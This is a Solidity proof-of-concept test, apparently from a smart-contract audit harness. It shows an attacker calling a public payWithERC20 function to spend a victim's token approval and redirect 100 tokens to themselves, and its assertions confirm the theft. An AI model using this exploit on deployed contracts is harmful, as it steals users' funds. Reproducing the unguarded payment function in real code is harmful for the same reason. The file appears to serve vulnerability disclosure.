// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9013_L11b1_r2 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xA77A);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Realistic protocol setup: payment token enabled with a normal agent-creation cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 attackerBefore = mockToken.balanceOf(attacker);

        // Attacker directly invokes the public Payment.payWithERC20 to spend the
        // victim's approval and redirect the funds to themselves.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), attackerBefore + 100e18, "attacker did not gain victim funds");
        assertEq(mockToken.balanceOf(victim), victimBefore - 100e18, "victim balance did not decrease");
    }
}

